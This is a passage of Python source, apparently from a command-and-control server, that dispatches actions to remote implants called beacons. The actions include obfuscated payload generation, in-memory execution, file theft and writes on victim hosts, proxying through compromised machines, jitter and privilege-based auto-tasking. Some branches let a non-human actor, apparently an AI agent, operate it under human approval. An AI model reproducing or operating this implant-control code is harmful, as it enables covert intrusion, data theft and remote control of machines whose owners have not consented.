            return handler(self, args)
        if action == "data_plane.get":
            return self.data_plane.get()
        if action == "data_plane.access_logs":
            from .access_log import AccessLog, redact_access_log_entry
            limit = max(1, min(1000, int(args.get("limit", 200) or 200)))
            entries = AccessLog(self.settings.runtime_dir / "data_plane" / "access_log.jsonl").read(limit=limit)
            if actor != "human":
                entries = [redact_access_log_entry(entry) for entry in entries]
            return entries
        if action == "data_plane.access_logs.clear":
            from .access_log import AccessLog
            removed = AccessLog(self.settings.runtime_dir / "data_plane" / "access_log.jsonl").clear()
            self.store.event("data_plane.access_logs.cleared", {"removed": removed}, actor=actor)
            return {"cleared": True, "removed": removed}
        if action == "data_plane.apply":
            return await self.data_plane.apply(
                enabled=bool(args.get("enabled", True)),
                host=str(args.get("host", "0.0.0.0")),
                port=int(args.get("port", 61325)),
                public_host=str(args.get("public_host", "")),
                tls_enabled=(bool(args.get("tls_enabled", False)) if "tls_enabled" in args else None),
            )
        if action == "data_plane.start":
            return await self.data_plane.start(
                host=str(args.get("host", "0.0.0.0")),
                port=int(args.get("port", 61325)),
                public_host=str(args.get("public_host", "")),
                tls_enabled=(bool(args.get("tls_enabled", False)) if "tls_enabled" in args else None),
            )
        if action == "data_plane.stop":
            return await self.data_plane.stop()
        if action == "tls.self_signed":
            from .tls_manager import generate_self_signed
            result = generate_self_signed(
                self.settings.config_dir,
                common_name=str(args.get("common_name") or "localhost"),
            )
            self.store.event("tls.self_signed", {"fingerprint_sha256": result.get("fingerprint_sha256")}, actor=actor)
            return result
        if action == "listener.protocols":
            return self.listeners.protocols()
        if action == "listener.create":
            return await self.listeners.create(
                protocol=str(args.get("protocol", "udp")),
                host=str(args.get("host", "0.0.0.0")),
                port=int(args.get("port", 0)),
                public_host=str(args.get("public_host") or ""),
                options=args.get("options") or {},
            )
        if action == "listener.list":
            return self.listeners.list()
        if action == "listener.show":
            return self.listeners.get(str(args.get("listener_id", "")))
        if action == "listener.start":
            return await self.listeners.start(str(args.get("listener_id", "")))
        if action == "listener.restart":
            return await self.listeners.restart(str(args.get("listener_id", "")))
        if action == "listener.stop":
            return await self.listeners.stop(str(args.get("listener_id", "")))
        if action in {"listener.remove", "listener.delete"}:
            return await self.listeners.remove(str(args.get("listener_id", "")))
        if action == "auto.global.get":
            return {"tasks": self._global_auto_tasks()}
        if action == "auto.global.set":
            return self._set_global_auto(args)
        if action == "group.list":
            return self._list_groups()
        if action == "group.default.get":
            return self._get_default_group()
        if action == "group.default.set":
            return self._set_default_group(args)
        if action == "group.create":
            return self._create_group(args)
        if action == "group.update":
            return self._update_group(args)
        if action == "group.delete":
            return self._delete_group(str(args.get("group_id", "")))
        if action == "group.batch_dispatch":
            return self._batch_dispatch_group(args)
        if action == "file.artifact.list":
            return self.file_manager.list_artifacts()
        if action == "file.artifact.show":
            return self.file_manager.show_artifact(str(args.get("artifact_id", "")))
        if action == "file.artifact.delete":
            return self.file_manager.delete_artifact(str(args.get("artifact_id", "")))
        if action == "file.ticket.list":
            return self.file_manager.list_tickets(include_url=actor == "human")
        if action == "file.ticket.create":
            return self.file_manager.create_ticket(args)
        if action == "file.ticket.update":
            return self.file_manager.update_ticket(str(args.get("ticket_id", "")), args)
        if action == "file.ticket.delete":
            return self.file_manager.delete_ticket(str(args.get("ticket_id", "")))
        if action == "file.ticket.delete_invalid":
            return self.file_manager.delete_invalid_tickets()
        if action == "file.settings.get":
            return self.file_manager.settings()
        if action == "file.settings.set":
            return self.file_manager.set_settings(args)
        if action == "file.collect":
            self.data_plane.ensure_ready()
            return self.file_manager.collect(args)
        if action == "file.push":
            self.data_plane.ensure_ready()
            return self.file_manager.push(args)
        if action == "file.memexec":
            self.data_plane.ensure_ready()
            return self.file_manager.memexec(args)
        if action == "proxy.get":
            return self.proxy.get(include_stashed=bool(args.get("include_stashed", False)))
        if action == "proxy.logs":
            return self.proxy.logs(int(args.get("limit", 200) or 200))
        if action == "proxy.logs.clear":
            return self.proxy.clear_logs()
        if action == "proxy.config.set":
            payload = dict(args or {})
            apply = bool(payload.pop("apply", False))
            incoming = payload.get("config") if isinstance(payload.get("config"), dict) else payload
            self.proxy.update_config(incoming)
            if apply:
                if self.proxy._running:
                    await self.proxy.stop(persist_disabled=False)
                if self.proxy._config.get("enabled"):
                    await self.proxy.start()
            return self.proxy.get()
        if action == "proxy.start":
            await self.proxy.start()
            return self.proxy.get()
        if action == "proxy.stop":
            await self.proxy.stop()
            return self.proxy.get()
        if action == "proxy.password.reset":
            return self.proxy.reset_password(args.get("password"))
        if action == "proxy.beacon.select":
            return self.proxy.select_beacon(args.get("mode"), args.get("beacon_id"))
        if action == "proxy.beacon.list":
            return self.proxy.get(include_stashed=bool(args.get("include_stashed", False))).get("beacons", [])
        if action == "proxy.beacon.status":
            return self.proxy.beacon_status(args.get("beacon_id", ""))
        if action == "proxy.beacon.start":
            return self.proxy.start_beacon_session(args.get("beacon_id", ""))
        if action == "proxy.beacon.stop":
            return self.proxy.stop_beacon_session(args.get("beacon_id", ""))
        if action == "proxy.connection.list":
            return self.proxy.get().get("connections", [])
        if action == "proxy.connection.close":
            return self.proxy.close_connection(args.get("connection_id", ""))
        if action == "proxy.connection.close_all":
            return self.proxy.close_all_connections(args.get("beacon_id", ""))
        if action == "payload.template.list":
            return self.payload_templates.list()
        if action == "payload.template.get":
            try:
                return self.payload_templates.get(str(args.get("template_id") or ""))
            except PayloadTemplateError as exc:
                raise RuntimeErrorBase(str(exc)) from exc
        if action == "payload.template.save":
            try:
                return self.payload_templates.save(str(args.get("template_id") or ""), args)
            except PayloadTemplateError as exc:
                raise RuntimeErrorBase(str(exc)) from exc
        if action == "payload.template.reset":
            try:
                return self.payload_templates.reset(str(args.get("template_id") or ""))
            except PayloadTemplateError as exc:
                raise RuntimeErrorBase(str(exc)) from exc
        if action == "payload.template.create":
            try:
                return self.payload_templates.create(
                    str(args.get("name") or ""),
                    base_id=args.get("base_id"),
                    profile=args.get("profile"),
                )
            except PayloadTemplateError as exc:
                raise RuntimeErrorBase(str(exc)) from exc
        if action == "payload.template.delete":
            try:
                return self.payload_templates.delete(str(args.get("template_id") or ""))
            except PayloadTemplateError as exc:
                raise RuntimeErrorBase(str(exc)) from exc
        if action in {"payload.list", "payload.show"}:
            from .payload_builder import PayloadBuilder
            self._prune_expired_active_payloads()
            def public_payload(record: dict) -> dict:
                row = PayloadBuilder.public(record)
                if actor != "human":
                    for key in ("token", "download_url", "obfuscated_download_url", "methods", "dh_server_pub", "dh_prime", "tls_ca_pem"):
                        row.pop(key, None)
                return row
            if action == "payload.list":
                return sorted([public_payload(record) for record in self.active_payloads.values()], key=lambda item: item.get("created_at", ""), reverse=True)
            payload_id = str(args.get("payload_id", ""))
            for record in self.active_payloads.values():
                if record.get("id") == payload_id:
                    return public_payload(record)
            raise RuntimeErrorBase("payload not found")
        if action == "payload.revoke":
            from .payload_builder import PayloadBuilder
            payload_id = str(args.get("payload_id", ""))
            self._prune_expired_active_payloads()
            removed_tokens = []
            active_found = False
            for token, record in list(self.active_payloads.items()):
                if record.get("id") != payload_id and str(record.get("deployment_id") or "") != payload_id:
                    continue
                active_found = True
                record["revoked"] = True
                record["revoked_at"] = now_iso()
                self._onetime_waiters.pop(str(record.get("beacon_id") or ""), None)
                self.active_payloads.pop(token, None)
                removed_tokens.append(token)
                try:
                    (self.settings.runtime_dir / "active_payloads" / f"{token}.json").unlink(missing_ok=True)
                    (self.settings.runtime_dir / "onboarding_downloads" / f"{token}.json").unlink(missing_ok=True)
                except OSError:
                    pass
                self.store.event("payload.revoked", {"payload_id": payload_id, "beacon_id": record.get("beacon_id")})
            deployment_result = self.onboarding.revoke_deployment(payload_id)
            if deployment_result:
                removed_tokens.extend(deployment_result.get("removed_tokens") or [])
            if not active_found and not deployment_result:
                raise RuntimeErrorBase("payload not found")
            return {
                "payload_id": payload_id,
                "revoked": True,
                "removed_tokens": sorted(set(str(item) for item in removed_tokens if item)),
                "deployment_revoked": bool(deployment_result),
            }
        if action == "payload.rotate":
            from .payload_builder import PayloadBuilder
            payload_id = str(args.get("payload_id", ""))
            self._prune_expired_active_payloads()
            if self.onboarding.has_deployment(payload_id):
                return self.onboarding.rotate_payload(payload_id)
            found = None
            for token, record in list(self.active_payloads.items()):
                if record.get("id") == payload_id:
                    found = (token, record)
                    break
            if not found:
                raise RuntimeErrorBase("payload not found")
            old_token, record = found
            if str(record.get("payload_type") or "") == "onetime":
                return PayloadBuilder(self).rotate_onetime(record)
            updated_record = PayloadBuilder(self).regenerate(record, new_token=(str(args.get("token")) if args.get("token") else None))
            if record.get("_onboarding_instance"):
                def update_registration(stored):
                    for item in (stored.get("registrations") or {}).values():
                        if str(item.get("instance_token") or "") == old_token or str(item.get("beacon_id") or "") == str(record.get("beacon_id") or ""):
                            item["instance_token"] = str(updated_record.get("token") or "")
                            if item.get("status") == "online":
                                item["status"] = "online"
                self.onboarding.store.update(update_registration)
                self.onboarding._registered_tokens = None
            return updated_record
        if action == "payload.ttl":
            from .payload_builder import PayloadBuilder
            payload_id = str(args.get("payload_id", ""))
            try:
                ttl = int(args.get("ttl_seconds") or 0)
            except (TypeError, ValueError) as exc:
                raise RuntimeErrorBase("ttl_seconds must be an integer") from exc
            expires_at = 0 if ttl <= 0 else time.time() + max(30, ttl)
            self._prune_expired_active_payloads()
            updated_record = None
            for token, record in list(self.active_payloads.items()):
                if record.get("id") != payload_id and str(record.get("deployment_id") or "") != payload_id:
                    continue
                record["expires_at"] = expires_at
                record["revoked"] = False
                self.active_payloads[token] = record
                self._persist_active_payload(token, record, self.payload_sources.get(payload_id, ""))
                download_path = self.settings.runtime_dir / "onboarding_downloads" / f"{token}.json"
                if download_path.exists():
                    try:
                        data = read_encrypted_json(download_path, self.settings.data_dir) or {}
                        data.setdefault("record", {})["expires_at"] = expires_at
                        data["record"]["revoked"] = False
                        write_encrypted_json(download_path, self.settings.data_dir, data)
                    except Exception:
                        pass
                updated_record = record
            deployment = self.onboarding.update_payload_expiry(payload_id, expires_at)
            if updated_record is not None:
                return PayloadBuilder.public(updated_record)
            if deployment is not None:
                return {
                    "id": payload_id,
                    "deployment_id": payload_id,
                    "expires_at": expires_at,
                    "revoked": False,
                    "ttl_applied": True,
                }
            raise RuntimeErrorBase("payload not found")
        if action == "payload.generate_registration":
            self.data_plane.ensure_ready()
            return self.onboarding.generate_registration_payload(args)
        if action == "payload.generate_onetime":
            self.data_plane.ensure_ready()
            return self.onboarding.generate_one_time_payload(args)
        if action == "onboard.rules.list":
            return self.onboarding.list_rules()
        if action == "onboard.rules.add":
            return self.onboarding.add_rule(args)
        if action == "onboard.rules.update":
            return self.onboarding.update_rule(str(args.get("rule_id", "")), args)
        if action == "onboard.rules.delete":
            return self.onboarding.delete_rule(str(args.get("rule_id", "")))
        if action == "onboard.registrations.list":
            return self.onboarding.list_registrations(include_secrets=actor == "human")
        if action == "payload.obfuscate":
            return self.runtime_payload_obfuscate(args)
        if action == "beacon.list":
            return self.list_beacons(include_removed=bool(args.get("include_removed", False)))
        if action == "beacon.show":
            return self.get_beacon(str(args.get("beacon_id", "")))
        if action == "beacon.stop_queue":
            return self.tasks.purge_queued(str(args.get("beacon_id", "")))
        if action == "beacon.order.set":
            order = list(dict.fromkeys(str(item) for item in (args.get("beacon_ids") or []) if str(item)))
            self.store.write_json("beacon_order.json", {"order": order, "updated_at": now_iso()})
            self.store.event("beacon.order_updated", {"count": len(order)})
            return {"order": order}
        if action == "beacon.settings":
            return self._beacon_settings(args)
        if action == "beacon.note":
            return self._beacon_note(args)
        if action == "beacon.stash":
            return self._beacon_stash(args)
        if action in {"beacon.clear", "beacon.clear_all"}:
            return self._beacon_clear()
        if action == "task.create":
            return self._task_create(args)
        if action == "task.list":
            raw_output_limit = args.get("output_limit", 1200)
            if raw_output_limit is None or raw_output_limit == "":
                raw_output_limit = 1200
            try:
                output_limit = max(0, int(raw_output_limit))
            except (TypeError, ValueError):
                output_limit = 1200
            tasks = self.tasks.list_tasks(
                beacon_id=args.get("beacon_id"),
                limit=int(args.get("limit", 200) or 200),
                compact=bool(args.get("compact", False)),
                output_limit=output_limit,
            )
            return [self._redact_task_for_ai(item) for item in tasks] if actor != "human" else tasks
        if action == "task.show":
            task = self.tasks.get_task(str(args.get("task_id", "")))
            return self._redact_task_for_ai(task) if actor != "human" else task
        if action == "task.cancel":
            return self.tasks.cancel_task(str(args.get("task_id", "")))
        if action == "result.get":
            return self.tasks.get_task(str(args.get("task_id", "")))
        if action == "script.run":
            return self._script_run(args)
        if action == "file.list":
            beacon_id = str(args.get("beacon_id", ""))
            plugin = self._platform_plugin(beacon_id, "lls", "wls")
            return self._queue_file_task(args, plugin, {"path": args.get("path", ".")})
        if action == "file.read":
            beacon_id = str(args.get("beacon_id", ""))
            plugin = self._platform_plugin(beacon_id, "lcat", "wcat")
            return self._queue_file_task(args, plugin, {"path": args.get("path", ""), "offset": args.get("offset", 0), "length": args.get("length", 4 * 1024 * 1024)})
        if action == "file.write":
            beacon_id = str(args.get("beacon_id", ""))
            plugin = self._platform_plugin(beacon_id, "ltee", "wtee")
            return self._queue_file_task(args, plugin, {"path": args.get("path", ""), "content": args.get("content", ""), "content_b64": args.get("content_b64"), "mode": args.get("mode", "overwrite")})
        if action == "file.download":
            beacon_id = str(args.get("beacon_id", ""))
            plugin = self._platform_plugin(beacon_id, "ldd", "wdd")
            return self._queue_file_task(args, plugin, {"op": "read", "path": args.get("path", ""), "offset": args.get("offset", 0), "length": args.get("length", 1024 * 1024)})
        if action == "file.upload":
            return self._upload_file(args)
        if action == "file.upload_chunk":
            return self._upload_chunk(args)
        if action == "plugin.list":
            return self.plugins.list(
                kind=args.get("kind"),
                include_source=bool(args.get("include_source")),
                compact=bool(args.get("compact", False)),
            )
        if action == "plugin.help":
            return self.plugins.help(
                query=str(args.get("query", "")),
                kind=args.get("kind"),
                platform=str(args.get("platform", "")),
            )
        if action == "plugin.show":
            kind = str(args.get("kind", "implant"))
            name = str(args.get("name", ""))
            source = self.plugins.read_source(kind, name)
            detail = self.plugins.help_detail(kind, name)
            detail["source"] = source
            return detail
        if action == "plugin.help.get":
            return self.plugins.help_detail(str(args.get("kind", "implant")), str(args.get("name", "")))
        if action == "plugin.help.save":
            kind = str(args.get("kind", "implant"))
            name = str(args.get("name", ""))
            payload = args.get("help") if "help" in args else args.get("content", "")
            return self.plugins.save_help(kind, name, payload)
        if action == "plugin.help.reset":
            return self.plugins.reset_help(str(args.get("kind", "implant")), str(args.get("name", "")))
        if action == "plugin.create":
            return self.plugins.create(
                str(args.get("kind", "implant")),
                str(args.get("name", "")),
                source=args.get("source"),
                command=str(args.get("command", "")),
                overwrite=bool(args.get("overwrite", False)),
                platform=str(args.get("platform", "")),
            )
        if action == "plugin.save":
            return self.plugins.save_source(str(args.get("kind", "implant")), str(args.get("name", "")), str(args.get("source", "")))
        if action == "plugin.delete":
            return self.plugins.delete(str(args.get("kind", "implant")), str(args.get("name", "")))
        if action == "plugin.reload":
            return self.plugins.reload(str(args.get("kind", "implant")), str(args.get("name", "")))
        if action == "audit.tail":
            return self.store.recent_events(limit=int(args.get("limit", 200)))
        if action == "protocol.upgrade":
            beacon_id = str(args.get("beacon_id", ""))
            self.get_beacon(beacon_id)
            target = str(args.get("protocol", ""))
            if target not in {"tcp", "udp", "http", "https", "dns"}:
                raise RuntimeErrorBase("unsupported protocol")
            payload = {
                "protocol": target,
                "host": args.get("host", ""),
                "port": args.get("port"),
                "transport_code": self._adapt_code_for_beacon(beacon_id, get_transport_source(target)),
            }
            for key in ("url", "token", "key"):
                if args.get(key):
                    payload[key] = args[key]
            return self.tasks.create_task(
                beacon_id,
                plugin="upgrade",
                args=payload,
                risk="R2",
                display=f"协议升级 {target}",
            )
        if action == "approval.list":
            return self._list_approvals(status=args.get("status"), redact=actor != "human")
        if action == "approval.pending":
            return self._list_approvals(status="pending", redact=actor != "human")
        if action == "approval.history":
            return self._approval_history(args, redact=actor != "human")
        if action == "approval.policy.get":
            return self.approval_policy_snapshot()
        if action == "approval.policy.set":
            patch = args.get("approval_policy") if isinstance(args.get("approval_policy"), dict) else (
                args.get("policy") if isinstance(args.get("policy"), dict) else args
            )
            return self.set_approval_policy(
                mode=str(args.get("approval_mode") or args.get("mode") or self.approval_mode),
                patch=patch,
            )
        if action == "approval.show":
            approval_id = str(args.get("approval_id", ""))
            record = self.store.read_json(f"approvals/{approval_id}.json")
            if not record:
                raise RuntimeErrorBase("approval not found")
            return self._redact_secrets(record) if actor != "human" else record
        if action == "approval.approve":
            return await self._approve_approval(str(args.get("approval_id", "")), actor, via="single")
        if action == "approval.reject":
            return self._reject_approval(
                str(args.get("approval_id", "")),
                suggestion=str(args.get("suggestion", args.get("reason", "")) or "").strip(),
                actor=actor,
                via="single",
            )
        if action == "approval.approve_all":
            return await self._approve_all_approvals(actor)
        if action == "approval.reject_all":
            return self._reject_all_approvals(actor)
        raise RuntimeErrorBase(f"unknown action: {action}")

    def runtime_payload_obfuscate(self, args: dict) -> dict:
        from .payload_builder import PayloadBuilder

        return PayloadBuilder(self).obfuscate(
            str(args.get("payload_id", "")),
            method=str(args.get("method", "direct_echo")),
            enabled=bool(args.get("enabled", True)),
        )

    def payload_source(self, payload_id: str, variant: str = "normal") -> str:
        if variant == "obfuscated":
            for candidate in self.active_payloads.values():
                if candidate.get("id") == payload_id and candidate.get("_obfuscated_launcher"):
                    return str(candidate["_obfuscated_launcher"])
            raise RuntimeErrorBase("obfuscated payload expired or not found")
        source = self.payload_sources.get(payload_id)
        if source is None:
            for candidate in self.active_payloads.values():
                if candidate.get("id") == payload_id and candidate.get("_normal_launcher"):
                    return str(candidate["_normal_launcher"])
            raise RuntimeErrorBase("payload expired or not found")
        return source

    def _beacon_clear(self) -> dict:
        # Fleet list cleanup only. Task results, approvals, groups, queues,
        # active payloads and transfer state are historical/runtime data and
        # are intentionally preserved.
        removed = 0
        for directory in self.store.list_dirs("beacons"):
            self.store.delete(f"beacons/{directory.name}")
            removed += 1
        self.store.write_json("beacon_order.json", {"order": [], "updated_at": now_iso()})
        self.store.event("beacon.fleet_cleared", {"removed": removed, "history_preserved": True}, actor="human")
        return {"removed": removed, "history_preserved": True}

    def _beacon_stash(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        record = self.get_beacon(beacon_id)
        record["stashed"] = bool(args.get("stashed", True))
        record["stashed_at"] = now_iso() if record["stashed"] else None
        self.store.write_json(f"beacons/{beacon_id}/beacon.json", record)
        self.store.event("beacon.stash_changed", {"beacon_id": beacon_id, "stashed": record["stashed"]}, actor="human")
        return {"id": beacon_id, "stashed": record["stashed"], "stashed_at": record.get("stashed_at")}

    def _beacon_note(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        record = self.get_beacon(beacon_id)
        note = str(args.get("note", ""))
        record["note"] = note
        record["note_updated_at"] = now_iso()
        self.store.write_json(f"beacons/{beacon_id}/beacon.json", record)
        self.store.event("beacon.note_updated", {"beacon_id": beacon_id, "note": note}, actor="human")
        return {"id": beacon_id, "note": note, "note_updated_at": record["note_updated_at"]}

    def _beacon_settings(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        record = self.get_beacon(beacon_id)
        raw = args.get("settings") or {}
        current = record.get("settings") or {}
        fast = max(1.0, min(float(raw.get("fast_interval", current.get("fast_interval", 5))), 600.0))
        slow = max(fast, min(float(raw.get("slow_interval", current.get("slow_interval", 600))), 3600.0))
        finish = max(0.0, min(float(raw.get("finish_delay", current.get("finish_delay", 5))), 300.0))
        jitter = max(0.0, min(float(raw.get("jitter", current.get("jitter", 0.2))), 0.9))
        concurrency = max(1, min(int(raw.get("max_concurrent_tasks", current.get("max_concurrent_tasks", 8))), 64))
        interval = float(raw.get("current_interval", record.get("heartbeat_interval") or fast))
        interval = max(fast, min(slow, interval))
        settings = {
            "fast_interval": fast,
            "slow_interval": slow,
            "finish_delay": finish,
            "jitter": jitter,
            "max_concurrent_tasks": concurrency,
            "current_interval": interval,
        }
        record.update({
            "settings": settings,
            "heartbeat_fast": fast,
            "heartbeat_slow": slow,
            "heartbeat_jitter": jitter,
            "result_finish_delay": finish,
            "max_concurrent_tasks": concurrency,
            "heartbeat_interval": interval,
        })
        self.store.write_json(f"beacons/{beacon_id}/beacon.json", record)
        task = self.tasks.create_control_task(beacon_id, "set_runtime_settings", settings)
        return {"task": task, "settings": settings}

    def _require_online_beacon(self, beacon_id: str) -> dict:
        record = self.get_beacon(beacon_id)
        if record.get("status") != "online":
            raise RuntimeErrorBase(f"beacon is {record.get('status', 'offline')}; task not dispatched until heartbeat returns")
        return record

    def _task_create(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        self._require_online_beacon(beacon_id)
        plugin = str(args.get("plugin", ""))
        return self.tasks.create_task(
            beacon_id,
            plugin=plugin,
            mode=str(args.get("mode", "plugin")),
            source=args.get("source"),
            args=args.get("args") or {},
            source_type=str(args.get("source_type", "plugin")),
            risk=str(args.get("risk", "R1")),
            display=str(args.get("display", plugin)),
        )

    def _script_run(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        self._require_online_beacon(beacon_id)
        return self.tasks.create_script_task(beacon_id, str(args.get("source", "")), args.get("args") or {})

    def _platform_plugin(self, beacon_id: str, linux_plugin: str, windows_plugin: str) -> str:
        beacon = self.get_beacon(beacon_id)
        return windows_plugin if str(beacon.get("platform", "")).lower() == "windows" else linux_plugin

    def _queue_file_task(self, args: dict, plugin: str, plugin_args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        self._require_online_beacon(beacon_id)
        return self.tasks.create_task(beacon_id, plugin=plugin, args=plugin_args, risk="R2", display=plugin)

    def _upload_chunk(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        self._require_online_beacon(beacon_id)
        path = str(args.get("path", ""))
        offset = int(args.get("offset", 0))
        b64 = str(args.get("content_b64", ""))
        mode = str(args.get("mode", "write"))
        data = base64.b64decode(b64)
        plugin = self._platform_plugin(beacon_id, "ldd", "wdd")
        task = self.tasks.create_task(
            beacon_id,
            plugin=plugin,
            args={"op": "write", "path": path, "mode": mode, "content_b64": b64, "offset": offset},
            risk="R2",
            display=f"上传分块 {path}",
        )
        return {"task": task, "path": path, "offset": offset, "bytes": len(data)}

    def _upload_file(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        self._require_online_beacon(beacon_id)
        path = str(args.get("path", ""))
        b64 = str(args.get("content_b64", ""))
        data = base64.b64decode(b64)
        temp = self.file_manager.store.new_temp_path("file_upload")
        temp.write_bytes(data)
        artifact = self.file_manager.store.create_artifact_from_temp(
            temp, name=str(args.get("name") or "upload.bin"), size=len(data),
            sha256=hashlib.sha256(data).hexdigest(), source="file.upload", beacon_id=beacon_id,
        )
        artifact_id = artifact["artifact_id"]
        plugin = self._platform_plugin(beacon_id, "ldd", "wdd")
        task = self.tasks.create_task(
            beacon_id,
            plugin=plugin,
            args={"op": "write", "path": path, "mode": "start", "content_b64": b64, "offset": 0},
            risk="R2",
            display=f"上传 {path}",
        )
        return {"task": task, "artifact_id": artifact_id, "bytes": len(data)}

    def _set_global_auto(self, args: dict) -> dict:
        record = {
            "tasks": self._normalize_auto_tasks(args.get("tasks") or []),
            "updated_at": now_iso(),
        }
        self.store.write_json("auto/global.json", record)
        self.store.event("auto.global_updated", {"tasks": len(record["tasks"])})
        return record

    @staticmethod
    def _auto_filter_list(value) -> list[str]:
        if value is None:
            return []
        if isinstance(value, str):
            return [part.strip() for part in re.split(r"[\n,]+", value) if part.strip()]
        if isinstance(value, (list, tuple, set)):
            return [str(part).strip() for part in value if str(part).strip()]
        return []

    def _normalize_auto_filters(self, raw) -> dict:
        if not isinstance(raw, dict):
            return {}
        out: dict[str, list[str]] = {}
        platform_values = self._auto_filter_list(raw.get("platforms") if raw.get("platforms") is not None else raw.get("platform"))
        platforms = [item.lower() for item in platform_values if item.lower() in {"linux", "windows"}]
        if platforms:
            out["platforms"] = list(dict.fromkeys(platforms))
        privilege_values = self._auto_filter_list(raw.get("privileges") if raw.get("privileges") is not None else raw.get("privilege"))
        aliases = {
            "user": "user", "normal": "user", "普通用户": "user",
            "root": "root",
            "administrator": "administrator", "admin": "administrator",
            "system": "system",
        }
        privileges = []
        for item in privilege_values:
            low = item.lower()
            if low in {"privileged", "high", "high_privilege", "高权限"}:
                privileges.extend(["root", "administrator", "system"])
            elif low in aliases:
                privileges.append(aliases[low])
            elif item in aliases:
                privileges.append(aliases[item])
        if privileges:
            out["privileges"] = list(dict.fromkeys(privileges))
        protocol_values = self._auto_filter_list(raw.get("protocols") if raw.get("protocols") is not None else raw.get("protocol"))
        protocols = [item.lower() for item in protocol_values if item.lower() in {"tcp", "udp", "http", "https", "dns"}]
        if protocols:
            out["protocols"] = list(dict.fromkeys(protocols))
        usernames = self._auto_filter_list(raw.get("usernames") if raw.get("usernames") is not None else raw.get("username"))
        if usernames:
            out["usernames"] = list(dict.fromkeys(usernames))
        hostnames = self._auto_filter_list(raw.get("hostnames") if raw.get("hostnames") is not None else raw.get("hostname"))
        if hostnames:
            out["hostnames"] = list(dict.fromkeys(hostnames))
        return out

    def _normalize_auto_tasks(self, tasks) -> list[dict]:
        out = []
        for item in tasks or []:
            if isinstance(item, str):
                command = item.strip()
                if command:
                    out.append({"plugin": command, "args": {}, "command": command, "filters": {}})
            elif isinstance(item, dict):
                plugin = str(item.get("plugin") or item.get("command") or "").strip()
                if plugin:
                    out.append({
                        "plugin": plugin,
                        "args": item.get("args") or {},
                        "command": str(item.get("command") or plugin),
                        "filters": self._normalize_auto_filters(item.get("filters") or {}),
                    })
        return out

    @staticmethod
    def _beacon_privilege(beacon: dict) -> str:
        explicit = str((beacon or {}).get("privilege_level") or (beacon or {}).get("privilege") or "").strip().lower()
        aliases = {
            "user": "user", "normal": "user", "普通用户": "user",
            "root": "root",
            "administrator": "administrator", "admin": "administrator",
            "system": "system",
        }
        if explicit in aliases:
            return aliases[explicit]
        platform = str((beacon or {}).get("platform") or "").strip().lower()
        username = str((beacon or {}).get("username") or "").strip()
        low = username.lower()
        if platform == "windows":
            if low in {"system", "nt authority\\system", "localsystem", "local system"} or low.endswith("\\system"):
                return "system"
            if low in {"administrator", "admin"} or low.endswith("\\administrator"):
                return "administrator"
            if (beacon or {}).get("is_admin") is True:
                return "administrator"
            return "user"
        if low == "root" or str((beacon or {}).get("uid") or (beacon or {}).get("euid") or "") == "0":
            return "root"
        if (beacon or {}).get("is_admin") is True:
            return "root"
        return "user"

    @staticmethod
    def _match_filter_patterns(value, patterns) -> bool:
        text = str(value or "").lower()
        for pattern in patterns or []:
            needle = str(pattern or "").strip().lower()
            if not needle:
                continue
            if any(ch in needle for ch in "*?["):
                if fnmatch.fnmatchcase(text, needle):
                    return True
            elif needle in text:
                return True
        return False

    def _auto_task_matches_beacon(self, task: dict, beacon: dict) -> bool:
        filters = (task or {}).get("filters") or {}
        if not filters:
            return True
        if not isinstance(beacon, dict) or not beacon:
            return False
        platform = str(beacon.get("platform") or "").strip().lower()
        if filters.get("platforms") and platform not in filters["platforms"]:
            return False
        if filters.get("privileges") and self._beacon_privilege(beacon) not in filters["privileges"]:
            return False
        if filters.get("usernames") and not self._match_filter_patterns(beacon.get("username", ""), filters["usernames"]):
            return False
        if filters.get("hostnames") and not self._match_filter_patterns(beacon.get("hostname", ""), filters["hostnames"]):
            return False
        if filters.get("protocols"):
            protocol = str(beacon.get("protocol") or "").strip().lower()
            if protocol not in filters["protocols"]:
                return False
        return True

    def _list_groups(self) -> list[dict]:
        out = []
        for directory in self.store.list_dirs("groups"):
            record = self.store.read_json(f"groups/{directory.name}/group.json")
            if record:
                out.append(record)
        return sorted(out, key=lambda item: item.get("created_at", ""))

    def _get_default_group(self) -> dict:
        record = self.store.read_json("auto/default_group.json", default={}) or {}
        group_id = str(record.get("group_id") or "").strip()
        group = None
        if group_id:
            group = self.store.read_json(f"groups/{group_id}/group.json", default=None)
            if not group:
                group_id = ""
        return {"group_id": group_id, "group": group, "updated_at": record.get("updated_at")}

    def _set_default_group(self, args: dict) -> dict:
        group_id = str(args.get("group_id") or "").strip()
        if group_id:
            group = self.store.read_json(f"groups/{group_id}/group.json", default=None)
            if not group:
                raise RuntimeErrorBase("group not found")
        self.store.write_json("auto/default_group.json", {"group_id": group_id, "updated_at": now_iso()})
        self.store.event("group.default_updated", {"group_id": group_id})
        return self._get_default_group()

    def _assign_default_group(self, beacon_id: str) -> None:
        default = self._get_default_group()
        group_id = str(default.get("group_id") or "").strip()
        if not group_id:
            return
        rel = f"groups/{group_id}/group.json"
        group = self.store.read_json(rel, default=None)
        if not group:
            return
        members = list(dict.fromkeys(group.get("beacon_ids") or []))
        if beacon_id in members:
            return
        members.append(beacon_id)
        group["beacon_ids"] = members
        group["updated_at"] = now_iso()
        self.store.write_json(rel, group)
        self.store.event("group.default_assigned", {"group_id": group_id, "beacon_id": beacon_id})

    def _create_group(self, args: dict) -> dict:
        name = str(args.get("name", "")).strip()
        if not name:
            raise RuntimeErrorBase("group name is required")
        group_id = new_id("grp_")
        record = {
            "id": group_id,
            "name": name,
            "beacon_ids": list(dict.fromkeys(args.get("beacon_ids") or [])),
            "batch_tasks": self._normalize_auto_tasks(args.get("batch_tasks") or args.get("auto_tasks") or []),
            "created_at": now_iso(),
            "updated_at": now_iso(),
        }
        self.store.write_json(f"groups/{group_id}/group.json", record)
        self.store.event("group.created", {"group_id": group_id, "name": name})
        return record

    def _update_group(self, args: dict) -> dict:
        group_id = str(args.get("group_id", ""))
        record = self.store.read_json(f"groups/{group_id}/group.json")
        if not record:
            raise RuntimeErrorBase("group not found")
        if "name" in args:
